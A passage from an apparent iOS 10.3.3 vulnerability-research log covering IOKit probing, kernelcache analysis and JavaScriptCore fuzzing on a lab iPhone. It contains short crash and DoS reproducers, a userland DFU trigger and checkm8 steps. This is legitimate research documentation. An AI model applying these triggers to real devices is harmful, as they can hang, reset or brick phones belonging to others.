  `ssh -i lab/keys/labkey -o HostKeyAlgorithms=+ssh-rsa \
      -o PubkeyAcceptedAlgorithms=+ssh-rsa -p 2222 root@127.0.0.1`
  (iOS 10 sshd only offers ssh-rsa/ssh-dss; modern OpenSSH needs the overrides).

Notes:
- root hash in /etc/master.passwd is the stock `alpine` DES hash; key auth is
  used instead.
- Because `/Library/LaunchDaemons` and sshd are on the rootfs, SSH should come up
  at boot even before the jailbreak app is re-run (untested).
- Earlier lesson: never `saveenv` with `rd=md0`; iBoot persists env to NVRAM and
  the device then boots to recovery until boot-args are cleared.

## 58. armv7 toolchain for iOS 10.3.3 (root lab)

Working recipe (see `lab/toolchain/build.sh`):
- SDK: theos `iPhoneOS10.3.sdk` (sparse checkout of github.com/theos/sdks).
- `clang -target armv7-apple-ios10.3 -isysroot <sdk> -marm`
  - `-marm` is mandatory: clang defaults to Thumb-2, but the synthesized entry
    point is entered in ARM state and dies with SIGILL at 0x4000.
  - `-Wl,-no_fixup_chains`: modern ld64 emits chained fixups that iOS 10's dyld
    does not understand.
  - `-Wl,-undefined,dynamic_lookup`: the trimmed SDK tbd is missing some libSystem
    exports (e.g. `vm_region`); dyld resolves them on device.
- Sign ad-hoc with entitlements (`toolchain/ents.plist`, platform-application,
  get-task-allow, run-unsigned-code, system-task-ports). Unsigned binaries are
  SIGKILLed by AMFI on this jailbreak; ldid-produced signatures gave SIGBUS.
- Push with scp over the iproxy tunnel, chmod +x, run as root.

Verified: `hello` prints uid=0; raw-syscall binary works; `kprobe` runs and
`task_for_pid(0)` returns KERN_FAILURE (root alone does not hand out the kernel
task port -- that is exactly the primitive we are hunting).

Automation: `lab/webkit/watchdog.sh` re-opens the corpus URL via `uiopen` if the
beacon log stops growing (screen lock / WebContent death), so runs continue
unattended and resume from the page's localStorage checkpoint.

## 59. 10.3.3 IOKit user-client recon + toolchain fixes

Toolchain gotchas found after the first working build:
- Signing with the `platform-application`/`system-task-ports` entitlement blob makes
  AMFI SIGKILL freshly signed binaries. Plain `codesign -f -s -` is accepted.
- The jailbreak trust cache is keyed to the remote file: overwriting a binary in
  place poisons it (SIGKILL) even with a good signature. `rm` the remote file
  before copying (build.sh now does this).
- IOKit has no usable link-time stub in the theos SDK, so tools resolve
  IOService*/IOConnect* with dlopen/dlsym against the device framework.

Reachable user clients from a root process on 10.3.3 (iosurf, `lab/tools/iosurf.c`):
  149 distinct IOClass values; open() types that succeed:
    IOSurfaceRoot           0,5,6,7
    SGXDriver543RC2         0,1,2
    AppleM2ScalerCSCDriver  2..7
    AppleJPEGDriver         2..7
    IOHIDResource           denied

Zero-argument method mapping (ioprobe, full output in
`artifacts/10.3.3_iomethods.txt`):
    SGXDriver543RC2 type 1   sel 0x01 struct -> OK
    AppleJPEGDriver type 2   sel 0x00, 0x02 struct -> OK
    AppleJPEGDriver type 3   sel 0x00, 0x02 struct -> OK
    IOSurfaceRoot/AppleM2ScalerCSCDriver need real struct inputs (badarg on empty)

Also downloaded for patch-diffing: iPhone5,1 10.3.4 (14G61) IPSW at
/tmp/ipsw1034.ipsw (1.9 GB) -- the security update that followed 10.3.3.

### 59.1 Why blind selector probing stops here
Size sweep (`lab/tools/iosize.c`) over the selectors that accepted an empty
struct shows every call returning 0xE00002BF (IPCError) once called out of the
order/session state the driver expects, including size 0. Blind probing cannot
recover the ABI: these clients are stateful (open a connection object, then
configure, then submit). Next step is therefore static: disassemble the driver's
external method table out of the 10.3.3 kernelcache (we already have
/tmp/kc1033.raw as a Mach-O) and use the real struct layouts, then fuzz only
valid states with correct sizes.

## 60. Static analysis toolkit for the 10.3.3 kernelcache (self-built)

`ipsw kernel extract` refuses prelinked (non-MH_FILESET) caches, so kexts are
carved manually:
- `tools/kc_carve.py <kc> <vmaddr> <out>` maps a vmaddr through the kernelcache
  segments (kext code lives in __PRELINK_TEXT, file 0x45e000 at vm 0x804b5000),
  parses the embedded kext Mach-O, writes the blob, and scans data for
  IOExternalMethodDispatch-like tables (fn ptr + 4 small ints).
- `tools/kc_dis.py <kc> <start> <end> [--thumb]` disassembles an address range
  directly out of the cache with capstone. iOS 10 armv7s kext code here is
  **Thumb**, and dispatch pointers carry the low bit (0x...41), so --thumb at the
  even address is required; ARM mode yields garbage.

AppleJPEGDriver (4.3.51) carved: kext @0x808e2000, __TEXT 0xf000 at
0x808e2000, __DATA at 0x808f1000, __LINKEDIT at 0x808f2000.
Candidate dispatch entries found in __DATA around 0x808f1998..0x808f1a10, spaced
0x18 bytes, handlers e.g. 0x808e6c41 / 0x808e6c6d / 0x808e6c99 / 0x808e6cc5
(Thumb). Disassembly shows the handler pattern: load an object from [r0+0x7c],
pull fields [r0+0x84]/[r0+0x8c], call an internal helper.

Next: recover the selector -> handler map (class method struct / array base) plus
declared scalar/struct in/out sizes, review each handler for unchecked sizes, and
only use the 10.3.4 diff to confirm hypotheses -- not as a source of a public bug.

## 61. IOSurface create-path probing on 10.3.3 (negative)

Tools: `tools/iossurf.c` (boundary dimensions), `tools/iossurf2.c` (caller-supplied
bytesPerRow/allocSize mismatches). Both drive the real libIOSurface through
dlopen (/System/Library/PrivateFrameworks/IOSurface.framework; CF comes from the
libSystem reexport).

Results:
- 96 valid surface configurations created; every returned allocSize equalled
  width*height*bytesPerElement. No integer overflow, no undersized allocation.
- Out-of-range dimensions (0x7fffffff, 0x80000000, 0xffffffff) are rejected by
  the driver, never partially allocated.
- bytesPerRow/allocSize are cross-checked: inconsistent values (bpr=1/16/63/255,
  alloc=1/16/256/4096) fail creation; a larger explicit bpr simply produces a
  correspondingly larger allocation (bpr=4096 -> alloc 262144, row 4096).
- No kernel panic; device and tunnel stayed healthy throughout.

Also confirmed: AppleJPEGDriver (all open types 2..7), SGXDriver543RC2 (1,2) and
AppleM2ScalerCSCDriver (2..5) return 0xE00002BF (IPCError) for every selector and
input size, i.e. the call is rejected before dispatch. SGX type 0 answers
0xE00002D8. Driving those clients needs their driver-specific init sequence,
which must come from static analysis of newUserClient/externalMethod, not from
blind probing.

Conclusion: IOSurface's create path is hardened on this build; the interesting
surface (if any) is in the stateful user clients, which are currently unreachable
without reversing their init path.

## 62. FINDING: typed-array `length` is configurable in JSC 603.3.8 -> engine DoS

Reproducer (iOS 10.3.3, armv7s, Safari's JavaScriptCore 603.3.8, run in-process
with lab/tools/jsrun):

    var a = new Float32Array(32);
    Object.defineProperty(a, "length", { get: function(){ return -2147483648; },
                                         configurable: true });
    var s = [...a];        // never returns

Evidence:
- The defineProperty SUCCEEDS. `a.length` then returns the getter's value
  (-2147483648, or 7, or 64 -- attacker chosen). Spec requires a TypeError:
  [[ArrayLength]] on an integer-indexed exotic object is non-configurable.
- Iteration-driven builtins use that value as the element count while element
  access stays bounds-checked against the real 32-element store:
    [...a]            -> hangs (length 2^31)
    map.call(a, ...)  -> result length 64, m[40] = undefined
    Array.from(a)     -> result length 64, f[40] = undefined
- No memory unsafety found in the checked paths: new Float32Array(a) and
  new Uint8Array(a) use the internal length (32); slice/subarray -> 32;
  concat -> [a]; a.set(64 elems) -> RangeError; a.fill(.., a.length) and
  a.copyWithin(.., a.length) clamp writes to the real 32 elements.
- Plain Arrays are safe: defineProperty on Array#length throws
  "Attempting to change configurable attribute of unconfigurable property."

Impact: engine hang / unbounded array growth. With length = 2^31 the process
allocates until jetsam, and because the hang holds the process the iOS watchdog
eventually resets the device -- this is what caused the two unexplained device
reboots during the corpus run (no panic log was ever written, consistent with a
watchdog reset rather than a kernel panic).

Status: real, reproducible, self-derived engine bug; currently a DoS, not a
kernel r/w primitive. Escalation ideas (untested):
- reentrancy: length getter that allocates heavily (forces GC) during iteration,
- the same override on other builtin paths (sort/filter/find/join/entries/
  values/keys/reduce) looking for one that sizes a buffer from the getter,
- JIT interaction: hot loop that has specialised on length before the override.

## 63. Reachable user-client map + AppleKeyStore lead (10.3.3)

Sweep of the remaining classes (ioprobe, per-class shell kill-timeout):
  open OK: IOSurfaceRoot(0,5,6,7), SGXDriver543RC2(0,1,2),
           AppleM2ScalerCSCDriver(2..7), AppleJPEGDriver(2..7),
           AppleKeyStore(0,1,2), AppleCredentialManager(0,1,2),
           ProvInfoIOKit(0,1,2), IOHDIXController(0,1,2),
           com_apple_driver_KeyDeliveryIOKit(0,1,2),
           com_apple_driver_FairPlayIOKit(0,1,2), AppleIPAppender(0,1,2)
  denied/invalid: IOHIDResource, AppleD1972PMU, AppleM68Buttons,
           IOUserEthernetResource

AppleKeyStore (com.apple.driver.AppleKeyStore, kext @0x81084000) is the only
client that does not reject calls: selectors 0x00 and 0x01 return success for
every structure-input size from 0 to 256 with zero-filled buffers, and the
reported output size never changes. That is the behaviour of a stub/zero-size
dispatch (a real handler would reject wrong sizes with kIOReturnBadArgument, as
the JPEG/SGX/scaler clients do), so it is not yet an attack surface.

Static carve of AppleKeyStore: __TEXT 0x29000 at 0x81084000, __DATA at
0x810ad000. The naive dispatch scan is unreliable on this binary (candidate
entries at 0x810adc18.. carry zero sizes); proper identification needs the
class's getExternalMethodForIndex/method struct.

Tooling note: the first ioscan opened every client in-process and leaked a
client that never returned (PID ran 20+ min at 100% CPU, starved sshd twice).
ioscan2 forks per client with a timeout, but Mach port rights are not inherited
across fork, so the child must re-look-up the service; that path still returns
empty and needs work. Safe pattern for now: one class per SSH invocation wrapped
in `& P=$!; sleep N; kill -9 $P`.

## 64. Web surface sweep on 10.3.3 (JSC + WebCore)

JavaScriptCore (in-process, jsrun2 fork/timeout harness):
- 10,000 template cases (matrix generator), 20,000 structured cases (22 families:
  arrays, proxies, regexp, strings, ArrayBuffer/DataView, Map/Set, Promise,
  generators, bind/apply, eval/Function, JSON, Date, Number, Symbol, accessors,
  array-likes, typed-array length, ToPrimitive, classes/species, iterators,
  defineProperty, strings), 5,000 mutated cases, plus a 624-case typed-array
  builtin matrix (26 methods x 8 length values x 3 kinds).
- Result: 0 crashes, 0 hangs. One previously reported bug only: TypedArray
  `length` can be replaced with an accessor -> DoS. Confirmed DoS-only.

WebCore (Safari, LAN pages, beacon-checkpointed driver):
- Batch 1: 600 heavy pages (random DOM/CSS/box-shadow/blur/SVG filters/canvas/
  nesting) -> OOM/jetsam on the A6, invalid as a fuzz signal; abandoned.
- Batch 2: 230 light pages (DOM/forms/editing, small SVG, canvas+WebGL basic,
  Workers, storage/IndexedDB, XHR/fetch, crypto/DOMParser, CSS variety, iframes/
  history/selection, media elements) -> 230/230 completed, 0 WebContent crashes.
- Batch 3: 160 subsystem pages (WebGL shader compile/link/draw/readPixels,
  media playbackRate/volume/seek, XSLTProcessor, WebSocket + URL/history edge
  lengths, @font-face unicode-range, Blob/FileReader/FormData, canvas
  drawImage/createPattern/getImageData/toDataURL edges, drag events, Range/
  selection) -> 160/160 completed, 0 WebContent crashes.

Totals: ~36,000 web-facing cases across engine and DOM; one engine bug (DoS).

Harness notes: jsrun2 (fork per case, parent timeout) kept sshd alive through
20,000 cases; the earlier shell-spawn harness starved sshd and is retired.
WebCore pages must stay small on this device (free memory ~150-320 MB, and a
single heavy CSS/DOM page triggers jetsam).

## 65. Root cause of the typed-array `length` DoS (source-level check)

WebKit source was fetched from the public repository at 2017 commits
(March: 203d5d55, July: a8b894ab) to compare against the device behaviour. The
exact 603.3.8 branch is not published, but the 2017 code is close.

Findings:
- `Object.defineProperty(typedArray, "length", {get})` succeeding is **legal**:
  `length` is an accessor on `%TypedArray%.prototype`, not an own data property,
  so an own accessor shadowing it is allowed by the spec. The device is not
  violating [[DefineOwnProperty]].
- `JSGenericTypedArrayView<Adaptor>::defineOwnProperty` (March and July 2017) only
  special-cases numeric indices and otherwise defers to `JSObject`'s generic
  path, consistent with that.
- The typed-array prototype methods (`map`, `slice`, `subarray`, `fill`, ...) use
  `thisObject->length()` — the internal length — which is why those paths clamp
  correctly on the device.
- The deviation is in **iteration**: on 10.3.3, spreading the array (and
  `Array.from`, and generic `Array.prototype.*.call`) yields as many elements as
  the shadowing getter reports (64, or 2^31), while element reads stay bounds
  checked and return `undefined`. So JSC 603.3.8's iteration path consults the
  own `length` property instead of the internal array length.

Impact remains a DoS (unbounded count), but it is a genuine engine deviation of
the "trusts an attacker-controlled length" class, not a spec-legal curiosity.

The relevant 2017 sources are kept at /tmp (JSGenericTypedArrayViewInlines.h,
JSGenericTypedArrayViewPrototypeFunctions.h, JSObject.cpp) for further reading.

## 66. Static audit notes: IOSurface handlers and entitlement strings

IOSurface user-client handlers were read from the kernelcache. Typical shape:

```
80666806: ldr r1, [r2, #0x1c]     ; args->scalarOutput
80666808: ldr r3, [r2, #0x20]     ; args->scalarOutputCount
8066680a: ldr sb, [r2, #0x30]     ; args->structureOutput
8066680e: adds r2, #0x34          ; &args->structureOutputSize
80666814: bl   0x80667070         ; real handler
```

The internal handler `0x80667070` (selector 2) indexes the per-client surface table
only after a bounds check:

```
806670a4: ldr r6, [r5]            ; surface id from structureInput
806670a6: ldr r0, [r4, #0xa4]     ; table count
806670aa: cmp r0, r6
806670ac: bls fail                ; id >= count -> fail
806670ae: ldr r0, [r4, #0xa0]     ; table base
806670b2: ldr r0, [r0, r6, lsl #2]
806670b6: cbz r0, fail
```

All 33 sites that load `[x+0xa0]` were enumerated; the ones that index by id have a
`[x+0xa4]` count comparison before the load (checked windows at 0x80667006,
0x80667132, 0x80667206, 0x80667296, 0x8066752a; 0x80666de6 is a destructor that
frees the table with `count*4`). No missing bounds check found in this pass.

Entitlement strings embedded in the kernelcache were extracted to
`artifacts/kernel_entitlements.txt` (79 unique `com.apple.private.*` values).
Graphics-related ones: `allow-explicit-graphics-priority`,
`ioavfamily.user-access-displaymemory`, `iosurfaceinfo`. These are candidates for
the gates that make AppleJPEGDriver / AppleM2ScalerCSCDriver / SGX answer
kIOReturnIPCError; testing whether an ad-hoc signed tool can carry them requires
the device.

## 67. MAJOR: software-triggered DFU from userland (IOPMrootDomain)

While mapping responsive user clients, `ioprobe IOPMrootDomain 0` (zero-argument
calls to selectors 0..0x3f, run as root from a normal tool) put the device into
**DFU mode**. Verified with irecovery:

    MODE: DFU   PRODUCT: iPhone5,1   CPID: 0x8950

Responding selectors on IOPMrootDomain (all four open types 0..3):
0x07, 0x09, 0x0a, 0x0c (zero-arg calls return KERN_SUCCESS). One of those (or the
set) drives the SoC into the bootrom USB-download state.

Consequences verified the same session:
- `ipwnder -e` (eclipsa/checkm8 path) **pwned on the first attempt**:
  `[checkm8_s5l8950x] pwned!`
- Unsigned images then load: patched iBSS ran, patched iBEC took over and the
  device reached Recovery. So the entire "no-buttons DFU" workflow works:
  software DFU -> checkm8 pwn -> unsigned iBSS/iBEC.

Caveats:
- The DFU trigger was performed as root from an unsandboxed process; whether a
  sandboxed app can reach IOPMrootDomain is untested (sandbox profile governs
  iokit-user-client-class). If it is reachable, this is an app-triggerable
  persistent DoS / brick-ish primitive.
- Booting the on-device NAND system from the patched iBEC failed (`boot`,
  `fsboot`, `reboot` all end in Recovery or DFU), because the patched iBEC cannot
  validate the device's kernel without an APTicket. The device was recovered with
  a signed 10.3.3 restore (14G60 still signed, verified with tsschecker).
- A patched iBEC built with `-c "go" ...` appears to make `reboot` land in DFU;
  use a clean `--rsa --debug -b ...` iBEC for system boots.

Value for the project: DFU entry no longer depends on button timing. The
remaining piece for a custom boot (probe ramdisk / patched kernelcache) is making
iBEC accept the ramdisk/kernel (ticket patch, or use the 9.3.5 ramdisk set the
kit uses for 32-bit devices), which can now be iterated entirely over USB.

## 68. Kernel clients that looked "gated" are single-connection; DART/Songbird fuzzed

Cause of the earlier IPCError wall: these user clients accept only one live
connection, and the output buffer size is checked. A probe that holds one
connection and passes a small (64-byte) output buffer reaches the real methods;
per-call reopen or oversized output buffers get a stub that returns IPCError.

Discovery sequence:
- `ioprobe AppleSongbirdDriver 0` (one connection, 64-byte out) -> selectors
  0x00, 0x03, 0x04 return OK for struct input; size sweep shows **any** size
  (0..96) accepted.
- `iosize` with an 8192-byte out buffer -> IPCError for every size; with a
  64-byte out buffer -> OK. The output-size check was the gate.
- Same pattern for IODARTMapper selectors 0xc/0xe (DMA remapper) and
  AppleKeyStore selectors 0/1: any input size accepted once the connection is
  held with a small output buffer.

Fuzzing (single held connection, scalar call then struct call, random size up to
2 KB, five content patterns, per-case logging):
- AppleSongbirdDriver: 2,000 + 20,000 cases -> no crash, no anomaly.
- IODARTMapper (0xc/0xe): 1,500 + 10,000 cases -> no crash, no anomaly.
- Device stable throughout; no panics, no resets.

So the DART and audio-DSP user clients do validate or ignore the input; no
memory-safety bug was triggered. Combined with the earlier IOSurface (hardened),
WebKit (~36k cases, one DoS-only engine bug) and the filesystem/service audit
(clean), the reachable surface on this device/OS has not yielded a primitive.

Note: `build.sh` masked compile errors with `|| true`, which once pushed a stale
binary during this work; check the compiler exit status before trusting a build.

## 69. AppleJPEGDriver unlocked; 25k mutated-JPEG fuzz clean

The GPU/JPEG clients are owned from boot: killing `backboardd` and `SpringBoard`
and probing immediately (single held connection, 64-byte output buffer) reaches
the real clients:

    AppleJPEGDriver      selectors 0x00, 0x02 -> struct input accepted, 0..4096 bytes
    SGXDriver543RC2      all selectors -> 0xE00002D8 (not ready)
    AppleM2ScalerCSCDriver  opens, no selectors respond in 0..0x10

Input cap for AppleJPEGDriver: every size 0..4096 is accepted; 4097+ returns
IPCError. A valid 160-byte 1x1 JPEG and a 1447-byte 32x32 JPEG both return
success (rc=0) on selectors 0 and 2; a 5.4 KB JPEG is rejected by the cap.

Fuzzing (held connection, scalar(0) then struct, 64-byte output):
- random content, 20,000 cases, selectors 0/2 -> no crash.
- mutation of a valid 32x32 JPEG (bit flips, byte sets, insert/delete, 2-byte
  length-field corruption, appends; length clamped to 4096), 20,000 cases ->
  no crash. A 5,000-case run on a 1x1 seed was also clean.
- lifecycle stress (`iolife2`: open, 4 selectors, close; 2000 cycles) -> clean.

Lifecycle stress also run on Songbird/DART/KeyStore/IOSurfaceRoot (1500 cycles
each): no double-release.

Status: the JPEG client is genuinely reachable and takes image data up to 4 KB,
but 25k mutations produced no fault. The driver may validate heavily, or the
struct may be a parameter block rather than raw JPEG; determining that needs the
handler's argument layout (static RE), not more blind input.

## 70. Device recovery after the DFU incident (operational)

The two kernel panics that dropped the phone to DFU were **sockH3lix's own
exploit**, not our probing:

    panic: vm_map_delete(0xcc6e37a0,0x80312000,0x80322000): no map entry
    panic: Spinlock timeout after 12583313 ticks
    Panicked task: pid 203 / pid 185: sockH3lix

Recovery path that worked:
- `idevicerestore -z` (no-restore) sends a personalized iBSS and gets the device
  into recovery; sending `setenv auto-boot true` + `reset` from there still fell
  back to DFU.
- `idevicerestore -y /tmp/ipsw1033.ipsw` (update restore, 10.3.3 14G60, still
  signed) fixed the device and **kept /var** (h3lix and Cydia survived).
- OpenSSH had to be reinstalled from Cydia. The 2011 `com.openssh.sshd.plist`
  uses launchd socket activation: it owned port 22, spawned `sshd -i` per
  connection, which exited 255, so every TCP connection hung with no banner.
- Fix: unload that job, start `sshd -D -p 2222` standalone (launchd job
  `com.tessera.sshd` in /Library/LaunchDaemons), port 22 also kept as a fallback.
- Diagnostic channel used while there was no shell: a .deb (`com.tessera.jbdiag`)
  whose postinst logs `id`, binaries, launchctl state, `sshd -t` and a 3 s
  `sshd -D -d` run to `/var/mobile/Library/Logs/CrashReporter/jbdiag.log`,
  pulled with `idevicecrashreport`. This is how the socket-activation conflict
  and the `mobile:wheel` plist ownership problem were found.

Note: `ioscan` was never the cause of the DFU transition; that theory is
retracted.

## 71. The 8.4.1 IOHIDResource double-release UAF is FIXED in 10.3.3

8.4.1 close handler (`0x806c1ebc`) released `[uc+0x80]` and left the pointer
dangling; the user-client free path released it again.

10.3.3 IOHIDFamily (0x8080d000), `IOHIDResourceDeviceUserClient` method table at
**0x8082c0d4** (sel0 fn 0x80824f81, sel1 0x80824f87, sel2 0x80824f93,
sel3 0x80824f99). Selector 1 reaches `0x80825cac`:

    80825cb2: ldr.w r0,[r4,#0x80]
    80825cb6: cbz   r0, 0x80825cce
    80825cb8: ldr   r1,[r0]
    80825cba: ldr.w r2,[r1,#0x188]   ; stop()
    80825cc0: blx   r2
    80825cc2: ldr.w r0,[r4,#0x80]
    80825cc8: ldr   r1,[r0]
    80825cca: ldr   r1,[r1,#0x14]    ; release()
    80825ccc: blx   r1
    80825cce: movs  r0,#0
    80825cd0: str.w r0,[r4,#0x80]    ; <-- pointer cleared

The `str` clears the field, so the double release cannot happen. The only
kernel UAF lead from the 8.4.1 phase does not exist on the target OS.

## 72. Exact-version JavaScriptCore fuzzing rig (Safari-603.3.8)

Built the WebKit that shipped on iOS 10.3.3 (tag Safari-603.3.8, commit
53317847cc) on macOS 26 with clang 21. Seven source patches were needed:

1. `wtf/Optional.h`: guard `bad_optional_access` with `!_LIBCPP_OPTIONAL`.
2. `ARM64Assembler.h`: `sys_icache_invalidate` for `OS(DARWIN) && !OS(IOS)`.
3. `jsc.cpp`: qualify `JSC::Handle` (clashes with MacTypes.h `Handle`).
4. `JSGlobalObjectFunctions.cpp`: fallback `U8_MAX_LENGTH` / `U8_APPEND_UNSAFE`.
5. `heap/EdenGCActivityCallback.cpp`: include `HeapInlines.h` (out-of-line -O1
   build otherwise has an undefined `Heap::vm`).
6. `CMakeLists.txt`: add `assembler/MacroAssemblerARM64.cpp` (missing from the
   CMake port) and `mac/MainThreadMac.mm` for Darwin.
7. `generic/WorkQueueGeneric.cpp`: `strdup` the thread name (real
   use-after-free: `threadName.ascii().data()` dangles into the new thread).

Python 2.7 is required by the build; a locally extracted 2.7.18 framework at
/tmp/py27f plus a wrapper at /tmp/py2 makes it work without touching the system.

Harness: `lab/tools/jscfuzz.cpp`, one fresh `JSGlobalContextCreateInGroup` per
input, 2 s execution limit, linked against `libJavaScriptCore.a` built with
`-fsanitize=address -fsanitize=fuzzer-no-link`.

Campaign settings that matter: `-fork=8 -ignore_timeouts=1 -ignore_ooms=1`.
Without `-fork`, a single hang (huge sparse array + `splice`) aborts the whole
run; with fork mode the batch is killed and fuzzing continues.

First campaign (120 s smoke): cov 32k, ~42k execs. Full campaign: cov 51k+,
corpus 4k, no crash in the first ~37k execs.

## 73. On-device JavaScriptCore test rig

Two small armv7 tools that link nothing at build time (JavaScriptCore is
dlopen'ed, symbols via dlsym) so they build against the 10.3 SDK snapshot:

- `lab/tools/devjs.c` - run one .js file with the device's own JSC.
- `lab/tools/devbatch.c` - run a list of .js files, 6 s SIGALRM per file
  (exits 124 on a hang), prints `IDX n RUN/OK` so a driver can resume after a
  crash. `/var/root/runbatch.sh` implements the resume loop.

This gives us an oracle for "does this bug exist in the binary that is actually
on the phone", with no host/architecture mismatch.

## 74. Verified JSC bug on 10.3.3: RopeBuilder overflow -> null deref (178385)

WebKit bug 178385 ("JSRopeString::RopeBuilder::append() should check for
overflows", fixed 2017-10, after 603.3.8) is present in the device engine:

    var str0 = new String('@hBg');
    var collat3 = new Intl.Collator();
    str10 = str0.padEnd(0x7FFFFFFC, 1);
    collat3[Symbol.toStringTag] = str10;
    collat3.toLocaleString();

On the host ASan build (603.3.8) this is a hard crash:

    AddressSanitizer: SEGV on address 0x0c
      JSC::JSString::length() const JSString.h:167
      JSC::JSRopeString::RopeBuilder::append(JSString*) JSString.h:266
      JSC::objectProtoFuncToString(ExecState*) ObjectPrototype.cpp:330

The rope length computation `int32_t(len + len) < 0` sets `m_jsString = nullptr`
and returns false; `objectProtoFuncToString` ignores the return value and calls
`release()`, which asserts / dereferences null.

**Reachability on the phone: no.** With 512 MB of RAM the 2 GB `padEnd` throws
before the rope is built; `devjs` on the device returns OK. The bug is real in
the shipped engine but not weaponisable on this hardware through this path.

Method note: the bug was found by diffing upstream WebKit fixes that landed
after Safari-603.3.8 (public patch information, no exploit code), extracting the
regression test, and replaying it against the exact engine.

## 75. IODARTMapper client: real methods, no size confusion

As root, `IOServiceOpen("IODARTMapper", type 0)` succeeds and selectors
0x0b, 0x0c and 0x0e are real struct methods (0x06-0x09 and 0x0f are
unsupported, 0x0a/0x0d return 0xE00002DB on both paths):

    sel 0x0b: needs out capacity >= 16, otherwise 0xE00002DB
    sel 0x0c: accepts out capacity 8 and up
    sel 0x0e: accepts everything, scalar path also returns 0

All three **zero the whole output buffer** and leave `outSize` unchanged. A
4096-byte input with a 16-byte output buffer zeroes exactly 16 bytes and
returns success, so the write length comes from the caller's output capacity,
not from an input field - no size confusion. The output never depends on input
content in the tests we ran, which matches the earlier result that 11,500 random
inputs all returned success.

## 76. `CDMAAES` is in AppleCDMA (baseband), not an AES accelerator

The class string lives at 0x80da38f3 inside the kext loaded at 0x80da0000:
`CFBundleName = AppleCDMA`, SDK `iphoneos10.3.internal`, `_PrelinkKmodInfo`
0x80da4b10. So the client that opens as root is the **baseband** interface's
AES helper. Faulting baseband firmware is not recoverable by an iOS restore, so
blind probing here is a different risk class from a kernel panic and was not
done.

## 77. Chain analysis: WebContent profile and the CreateThis bug

WebContent sandbox profile is in the 603.3.8 tree:
`Source/WebKit2/Resources/SandboxProfiles/ios/com.apple.WebKit.WebContent.sb`.
It imports `UIKit-apps.sb` and calls `(uikit-app 'with-opengl
'with-location-services)`, so the renderer has the ordinary app-level OpenGL /
IOSurface surface, plus mach-lookup for webinspector, PowerManagement.control,
accountsd.accountmanager and coremedia.audiodeviceclock, and outbound TCP/UDP.
No direct IOKit extras beyond what an app gets.

CVE-2018-4233 (used by the TNS Safari jailbreak on 64-bit 10.x/11.x) is the
"CreateThis can be effectful" DFG bug (WebKit bug 184013, fixed 2018-03-26,
five months after 10.3.3 shipped). The 10.3.3 engine has the unsound clobber
model:

    case CreateThis:
        read(MiscFields); read(HeapObjectCount); write(HeapObjectCount);
        return;                      // no clobber of the world

The fix moves CreateThis (with ToObject, ToNumber, HasGenericProperty,
GetDirectPname, InstanceOfCustom, ...) to `read(World); write(Heap)`.

However, replaying the upstream regression test
(`stress/create-this-property-change.js`) against the 603.3.8 build gives the
*fixed* result (709, getter executes), so the particular CSE/hoisting shape that
the public exploit relies on does not reproduce on this older DFG. The bug
class is present in the clobber model; a working trigger on 603.3.8 is still
open.

## 78. CVE-2018-4233 does not reproduce on 603.3.8 (both armv7 and arm64)

Replayed the upstream regression for WebKit bug 184013 on the exact engine,
on the host ASan build and on the device via devjs:

- `create-this-property-change.js` -> result 709, getter executed ("FIXED")
- the BlackHat type-confusion shape (Proxy constructor + double/JSValue array
  kind change, poison double 0x4141414141414141) -> no confusion, `arg[0]`
  still the stored double

So although 603.3.8's DFGClobberize still models CreateThis as non-effectful
(`read(MiscFields); read(HeapObjectCount); write(HeapObjectCount)`), the
optimisation that turns that into a structure-check hoist across the Proxy
`prototype` callback is not present in this engine generation. The bug class
was introduced by later DFG work and fixed in March 2018; iOS 10.3.3 predates
the introduction, not just the fix.

Practical consequence: the Safari jailbreak's WebKit bug (TNS / pwn_i8.js) is
not a usable link-1 candidate for this OS. A different JSC/WebCore bug is
needed.

## 79. IOSurface dispatch audit (10.3.3, base 0x8066bf7c)

24 entries, 20-byte stride. Variable-structure-input selectors: 0 (in var,
out 0x3c8), 9 (in var, out 4), 10 (in var, out var), 11 (in var, out 4),
19 (in var, out 0), 23 (in var, out 0).

Handlers share one prologue: if `args->structureInputDescriptor` (args+0x24)
is non-NULL they map the descriptor (`vtable+0x98`, 0x1000) and take
length/address from it (`vtable+0x60` / `+0x70`); otherwise they use
`structureInput` (args+0x1c) and `structureInputSize` (args+0x20), and the
output buffer at args+0x30 with its size at args+0x34.

Spot checks:
- sel 0 (create): delegates to 0x80666f38, which calls the standard
  unserialize routine at 0x806690d4 on (input, size) and then looks up
  properties; the 0x3c8-byte output is enforced by the dispatch check.
- sel 10: requires input size >= 9 **and** output size >= 9 before calling the
  worker (cmp r8,#9 / cmp fp,#9), so the fixed header is validated by the
  caller-level checks.

No missing size check turned up in the dispatch layer. The surface looks
defended at this level; a real bug would have to be inside one of the workers
(e.g. the surface property parser or the 0x80666f38 create path), which is a
deeper RE job.

## 80. Sandbox-reachable surface map (from the compiled profiles)

The sandbox kext (com.apple.security.sandbox, 0x80fb6000, 0x88000 bytes) carries
the compiled profile rules as strings. IOKit class names / service names that
appear there:

    IOSurfaceRootUserClient        (0x8066ab06, IOSurface kext)
    IOSurfaceAcceleratorClient     (0x8069882f, AppleM2ScalerCSCDriver)
    IOSurfaceAcceleratorCapabilitiesDict
    IOSurfaceSendRight
    IOMobileFramebufferUserClient  (0x80d010d7)
    IOMobileFramebuffer
    IOAcceleratorES                (0x80d224e3, IOAcceleratorFamily)
    AGXParameterBufferMaxSize / AGXCompilerService
    IOHIDLibUserClient             (0x80826fec, IOHIDFamily)
    IOHIDResourceDeviceUserClient
    com.apple.iohideventsystem
    com.apple.coremedia.sandboxserver
    coreanimation

This is the concrete list of in-sandbox IOKit surfaces a renderer/app escape
would have to go through. IOSurfaceRoot's dispatch layer was audited (section
79); the scaler, framebuffer, IOAccelerator and HID clients are the remaining
targets.

## 81. Structured IOSurface create: call shape still unknown

Feeding an XML serialized dictionary to IOSurfaceRoot selector 0 through
IOConnectCallMethod returns 0xe00002c2 (bad argument) for every input,
including a valid-looking surface dictionary and an empty dict, while the same
address through IOConnectCallStructMethod also returns bad argument. The
dispatch entry we decoded (sc_in 0, st_in variable, sc_out 0, st_out 0x3c8) does
not match the client's actual expectations, so the table at 0x8066bf7c is
probably not this class's table (or the class uses a switch-based
externalMethod). Recovering the real call shape from the device's
IOSurface.framework is the next step; random-byte fuzzing of this client (done
earlier, 11.5k cases) never reached the handler either, which is consistent
with a wrong call shape rather than a hardened parser.

## 82. Reaching IOSurface through the real framework

The kernel client's raw call shape could not be reproduced by hand (every
IOConnectCallMethod/StructMethod variant returns 0xe00002c2 before the handler).
Instead the public path is used: CoreFoundation and the private
